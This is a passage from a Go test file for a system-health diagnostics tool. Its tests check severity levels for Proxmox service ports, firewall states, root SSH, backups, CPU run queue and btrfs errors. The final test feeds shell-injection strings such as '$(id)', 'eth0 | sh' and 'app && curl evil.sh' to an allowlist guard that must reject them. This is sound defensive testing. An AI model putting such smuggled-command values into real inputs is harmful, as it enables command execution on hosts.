		if ins.Level == level && strings.Contains(ins.Message, msgSubstr) {
			return true
		}
	}
	return false
}

// BUG-016: PVE service ports 8006/3128/111 must surface as INFO, never WARN.
func TestPVEServicePortsSuppressed(t *testing.T) {
	ports := []models.PortEntry{
		{Port: 8006, Protocol: "tcp", Process: "pvedaemon"},
		{Port: 3128, Protocol: "tcp", Process: "spiceproxy"},
		{Port: 111, Protocol: "tcp", Process: "rpcbind"},
	}

	// On PVE: no WARN about these ports, and an INFO "PVE service port" line.
	pve := models.SecurityInfo{IsPVE: true, ListeningPorts: ports}
	got := ApplyThresholds(res(pve), defaultThresh, platform.EnvBareMetal, platform.ContainerContext{})
	if hasInsight(got, "WARN", "unexpected port") {
		t.Errorf("PVE host should not WARN on 8006/3128/111, got %+v", got)
	}
	if !hasInsight(got, "INFO", "PVE service port") {
		t.Errorf("expected INFO PVE service port line, got %+v", got)
	}

	// Non-PVE control: the same ports remain a WARN.
	nonPVE := models.SecurityInfo{IsPVE: false, ListeningPorts: ports}
	gotNon := ApplyThresholds(res(nonPVE), defaultThresh, platform.EnvBareMetal, platform.ContainerContext{})
	if !hasInsight(gotNon, "WARN", "unexpected port") {
		t.Errorf("non-PVE host should WARN on 8006/3128/111, got %+v", gotNon)
	}
}

// BUG-017: an empty ruleset with pve-firewall active is INFO, not WARN.
func TestPVEFirewallNoFalsePositive(t *testing.T) {
	pve := models.FirewallInfo{Available: true, Backend: "nftables", Active: false, PVEFirewallActive: true}
	got := checkFirewall(pve)
	if hasLevel(got, "WARN") {
		t.Errorf("pve-firewall active should suppress the unprotected WARN, got %+v", got)
	}
	if !hasInsight(got, "INFO", "pve-firewall") {
		t.Errorf("expected INFO mentioning pve-firewall, got %+v", got)
	}

	// Control: same empty ruleset without pve-firewall stays a WARN.
	plain := models.FirewallInfo{Available: true, Backend: "nftables", Active: false}
	if !hasLevel(checkFirewall(plain), "WARN") {
		t.Errorf("empty ruleset without pve-firewall should WARN, got %+v", checkFirewall(plain))
	}
}

// On a cloud guest an empty host ruleset must NOT assert "unprotected" (the
// protection lives in the provider Security Group / NSG, a layer dsd can't read
// from inside the instance). It downgrades to INFO and names that layer.
// Credibility fix found on an AWS EC2 Debian box (2026-06-25).
func TestCloudGuestFirewallNoFalseUnprotected(t *testing.T) {
	for _, tc := range []struct{ provider, want string }{
		{"aws", "Security Group"},
		{"azure", "Network Security Group"},
		{"gcp", "VPC firewall"},
	} {
		fw := models.FirewallInfo{Available: true, Backend: "iptables", Active: false, CloudGuest: true, CloudProvider: tc.provider}
		got := checkFirewall(fw)
		if hasLevel(got, "WARN") {
			t.Errorf("%s guest with empty ruleset must not WARN 'unprotected', got %+v", tc.provider, got)
		}
		if !hasInsight(got, "INFO", tc.want) {
			t.Errorf("%s guest expected INFO naming %q, got %+v", tc.provider, tc.want, got)
		}
	}

	// Control: a non-cloud host with the same empty ruleset still WARNs.
	plain := models.FirewallInfo{Available: true, Backend: "iptables", Active: false}
	if !hasLevel(checkFirewall(plain), "WARN") {
		t.Errorf("non-cloud empty ruleset should still WARN, got %+v", checkFirewall(plain))
	}
}

// BUG-018: PermitRootLogin=yes is INFO on PVE (required), CRIT elsewhere.
func TestPVESSHRootLoginDowngraded(t *testing.T) {
	pve := models.SecurityInfo{IsPVE: true, SSHPermitRoot: true}
	got := ApplyThresholds(res(pve), defaultThresh, platform.EnvBareMetal, platform.ContainerContext{})
	if hasInsight(got, "CRIT", "root login") || hasInsight(got, "CRIT", "permits root") {
		t.Errorf("PVE host should not CRIT on root SSH, got %+v", got)
	}
	if !hasInsight(got, "INFO", "required for PVE management") {
		t.Errorf("expected INFO about PVE-required root SSH, got %+v", got)
	}

	// Non-PVE control: still CRIT.
	nonPVE := models.SecurityInfo{IsPVE: false, SSHPermitRoot: true}
	gotNon := ApplyThresholds(res(nonPVE), defaultThresh, platform.EnvBareMetal, platform.ContainerContext{})
	if !hasInsight(gotNon, "CRIT", "root login") {
		t.Errorf("non-PVE host should CRIT on root SSH, got %+v", gotNon)
	}
}

// BUG-019: no backup must be CRIT (not WARN) so it bubbles into the PVE summary.
// The node must have a backable (non-template) guest — BackupStatuses has one
// entry per such guest; a fresh/template-only node with nothing to back up no
// longer CRITs (#119 false-positive fix).
func TestPVENoBackupIsCrit(t *testing.T) {
	p := models.PVEInfo{IsPVE: true, APIReachable: true, QuorumOK: true, BackupAgeDays: -1,
		BackupStatuses: []models.PVEBackupStatus{{VMID: 100, Name: "vm", LastBackupDays: -1}}}
	got := checkPVE(p)
	if !hasInsight(got, "CRIT", "no successful backup") {
		t.Errorf("no backup on PVE must be CRIT, got %+v", got)
	}
	if hasInsight(got, "WARN", "no successful backup") {
		t.Errorf("no-backup finding must not remain WARN, got %+v", got)
	}
}

func TestIsPVEServicePort(t *testing.T) {
	for _, p := range []int{8006, 3128, 111} {
		if !IsPVEServicePort(p) {
			t.Errorf("port %d should be a PVE service port", p)
		}
	}
	for _, p := range []int{22, 80, 443, 9090} {
		if IsPVEServicePort(p) {
			t.Errorf("port %d should not be a PVE service port", p)
		}
	}
}

// Run-queue saturation: WARN at ≥2× cores, CRIT at ≥4× cores, silent below.
func TestCheckCPURunQueueSaturation(t *testing.T) {
	cases := []struct {
		name      string
		runQueue  int
		numCPU    int
		wantLevel string // "" = no run-queue insight expected
	}{
		{"healthy single runnable", 1, 4, ""},
		{"at core count", 4, 4, ""},
		{"just below warn", 7, 4, ""},
		{"warn at 2x", 8, 4, "WARN"},
		{"warn band", 12, 4, "WARN"},
		{"crit at 4x", 16, 4, "CRIT"},
		{"zero runqueue (non-linux)", 0, 4, ""},
		{"zero cpu guarded", 8, 0, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			// LoadAvg1 set to mirror the run queue (a genuinely sustained run queue
			// shows in the 1-min load average) so each tier is load-corroborated —
			// this test exercises the run-queue thresholds, not the observer-effect
			// guard (a low-load instantaneous spike is covered separately).
			cpu := models.CPUInfo{NumCPU: tc.numCPU, RunQueue: tc.runQueue, LoadAvg1: float64(tc.runQueue)}
			got := checkCPU(cpu, defaultThresh, platform.ContainerContext{})
			has := func(level string) bool {
				for _, ins := range got {
					if ins.Check == "CPU Load/RunQueue" && ins.Level == level {
						return true
					}
				}
				return false
			}
			if tc.wantLevel == "" {
				if has("WARN") || has("CRIT") {
					t.Errorf("%s: expected no CPU/RunQueue insight, got %+v", tc.name, got)
				}
				return
			}
			if !has(tc.wantLevel) {
				t.Errorf("%s: expected CPU/RunQueue %s, got %+v", tc.name, tc.wantLevel, got)
			}
		})
	}
}

// Context-switch rate and blocked count surface as supporting hints, not their own threshold.
func TestRunQueueHintsIncludeContext(t *testing.T) {
	cpu := models.CPUInfo{NumCPU: 2, RunQueue: 8, LoadAvg1: 2.0, ContextSwitchRate: 42000, ProcsBlocked: 3}
	got := checkCPU(cpu, defaultThresh, platform.ContainerContext{})
	var hints []string
	for _, ins := range got {
		if ins.Check == "CPU Load/RunQueue" {
			hints = ins.Hints
		}
	}
	if len(hints) == 0 {
		t.Fatal("expected CPU/RunQueue insight with hints")
	}
	joined := strings.Join(hints, "\n")
	if !strings.Contains(joined, "context switches/s") {
		t.Errorf("expected context-switch hint, got %v", hints)
	}
	if !strings.Contains(joined, "blocked on I/O") {
		t.Errorf("expected blocked-task hint, got %v", hints)
	}
}

// Single-core hosts must read "1 CPU", not "1 CPUs".
func TestRunQueueSingleCPUGrammar(t *testing.T) {
	cpu := models.CPUInfo{NumCPU: 1, RunQueue: 4, LoadAvg1: 2.5} // 4 >= 4*1 → CRIT; load (2.5×) corroborates
	got := checkCPU(cpu, defaultThresh, platform.ContainerContext{})
	var msg string
	for _, ins := range got {
		if ins.Check == "CPU Load/RunQueue" {
			msg = ins.Message
		}
	}
	if msg == "" {
		t.Fatal("expected a CPU/RunQueue insight")
	}
	if strings.Contains(msg, "1 CPUs") {
		t.Errorf("bad pluralization on single-core host: %q", msg)
	}
	if !strings.Contains(msg, "1 CPU ") {
		t.Errorf("expected 'on 1 CPU', got: %q", msg)
	}
}

// btrfs device errors: read/write I/O = CRIT (failing device), corruption-only = WARN.
func btrfsInsight(disk models.DiskInfo) (level, msg string, found bool) {
	for _, ins := range checkDiskExtras(disk) {
		if ins.Check == "Disk" && strings.Contains(ins.Message, "btrfs") {
			return ins.Level, ins.Message, true
		}
	}
	return "", "", false
}

func TestCheckDiskExtrasBtrfsIOErrorsCrit(t *testing.T) {
	disk := models.DiskInfo{BtrfsVolumes: []models.BtrfsVolume{{
		MountPoint: "/", Status: "errors", ShowRead: true, StatsRead: true,
		Devices: []models.BtrfsDev{{Path: "/dev/sda", ReadErrs: 0, WriteErrs: 5}},
	}}}
	level, msg, found := btrfsInsight(disk)
	if !found || level != "CRIT" {
		t.Fatalf("btrfs write I/O errors should be CRIT, got level=%q found=%v", level, found)
	}
	if !strings.Contains(msg, "I/O error") {
		t.Errorf("unexpected message: %q", msg)
	}
}

func TestCheckDiskExtrasBtrfsCorruptionWarn(t *testing.T) {
	disk := models.DiskInfo{BtrfsVolumes: []models.BtrfsVolume{{
		MountPoint: "/data", Status: "errors", ShowRead: true, StatsRead: true,
		Devices: []models.BtrfsDev{{Path: "/dev/sdb", CorruptErrs: 3}},
	}}}
	level, msg, found := btrfsInsight(disk)
	if !found || level != "WARN" {
		t.Fatalf("corruption-only should be WARN, got level=%q found=%v", level, found)
	}
	if !strings.Contains(msg, "scrub-correctable") {
		t.Errorf("unexpected message: %q", msg)
	}
}

func TestCheckDiskExtrasBtrfsIOWinsOverCorruption(t *testing.T) {
	// A device with both I/O and corruption errors → CRIT (I/O is the worse signal).
	disk := models.DiskInfo{BtrfsVolumes: []models.BtrfsVolume{{
		MountPoint: "/", Status: "errors", ShowRead: true, StatsRead: true,
		Devices: []models.BtrfsDev{{Path: "/dev/sda", ReadErrs: 2, CorruptErrs: 9}},
	}}}
	if level, _, _ := btrfsInsight(disk); level != "CRIT" {
		t.Errorf("I/O + corruption should be CRIT, got %q", level)
	}
}

func TestCheckDiskExtrasBtrfsMissingStillCrit(t *testing.T) {
	// Regression: missing-device DEGRADED path is unchanged.
	disk := models.DiskInfo{BtrfsVolumes: []models.BtrfsVolume{{
		MountPoint: "/", MissingDevs: 1, Status: "degraded", ShowRead: true,
	}}}
	if level, msg, found := btrfsInsight(disk); !found || level != "CRIT" || !strings.Contains(msg, "DEGRADED") {
		t.Errorf("missing device should stay CRIT/DEGRADED, got level=%q msg=%q", level, msg)
	}
}

// TestLooksLikeSafeToken is the boundary/threshold test for the shell-
// metacharacter-injection guard shared by correlate.go and heuristics_*.go
// (heuristics_aws.go, heuristics_db.go, heuristics_virt.go) — every "to
// inspect:"/"to fix:" hint that splices an untrusted, collector-sourced
// identifier now validates it with this allowlist first.
func TestLooksLikeSafeToken(t *testing.T) {
	t.Parallel()
	cases := []struct {
		name string
		in   string
		want bool
	}{
		{"empty", "", false},
		{"plain hostname", "web01", true},
		{"ipv4 with port", "10.0.0.1:6379", true},
		{"interface name", "eth0", true},
		{"device name", "nvme0n1", true},
		{"path", "/var/run/mysqld/mysqld.sock", true},
		{"email-like at-sign", "user@host", true},
		{"process comm", "nginx-worker", true},
		{"semicolon", "a;touch /x", false},
		{"pipe", "eth0 | sh", false},
		{"backtick command substitution", "10.0.0.1`whoami`", false},
		{"dollar-paren command substitution", "$(id)", false},
		{"ampersand", "app && curl evil.sh", false},
		{"space", "has space", false},
		{"redirect", "foo > /etc/passwd", false},
		{"single quote", "foo'bar", false},
		{"double quote", `foo"bar`, false},
	}
	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			if got := looksLikeSafeToken(tc.in); got != tc.want {
				t.Errorf("looksLikeSafeToken(%q) = %v, want %v", tc.in, got, tc.want)
			}
		})
	}
}
